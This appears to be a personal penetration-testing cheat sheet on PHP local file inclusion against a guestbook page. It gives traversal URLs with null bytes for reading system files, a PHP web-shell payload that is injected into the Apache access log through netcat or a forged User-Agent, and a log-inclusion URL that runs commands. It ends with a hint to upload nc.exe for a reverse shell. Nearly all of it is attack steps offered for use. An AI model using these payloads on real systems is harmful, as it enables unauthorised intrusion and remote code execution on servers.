## Goals
* LFI/RFI vulnerabilities allow an attacker to include a remote or local file into the webserver’s running PHP code.

## PHP include
* "Include" vulnerability
![image](https://user-images.githubusercontent.com/55306768/70602302-aae9b780-1c26-11ea-82b4-daaea6682e3d.png)

To display content
* `http://victim_ip/addguestbook.php?name=abc+2&comment=/&LANG=/../../../../../../windows/system32/drivers/etc/hosts%00&Submit=Submit`

* `http://victim_ip/addguestbook.php?name=abc+2&comment=/&LANG=/windows/system32/drivers/etc/hosts%00&Submit=Submit`

## Contaminating Log Files
Make log file to contain PHP code
* In attacker IP, `nc -nv victim_ip 80`
* Key in ONCE ONLY!!! and press ENTER a few times: `<?php echo shell_exec($_GET['cmd']);?>`
![image](https://user-images.githubusercontent.com/55306768/70605757-aecd0800-1c2d-11ea-88de-0f655f7ea67d.png)

* ** Can use Burp to manipulate User-agent to posion log** => User-agent: `<?php echo(exec($GET['cmd')); ?>`
## To execute code in contaminated log contamination and use LFI to read the result
* `http://victim_ip/addguestbook.php?name=abc&comment=b&cmd=ipconfig&LANG=../../../../../
../../xampp/apache/logs/access.log%00`
* **Can replace cmd with those in "File transfer" to upload nc.exe and create reverse shell.**

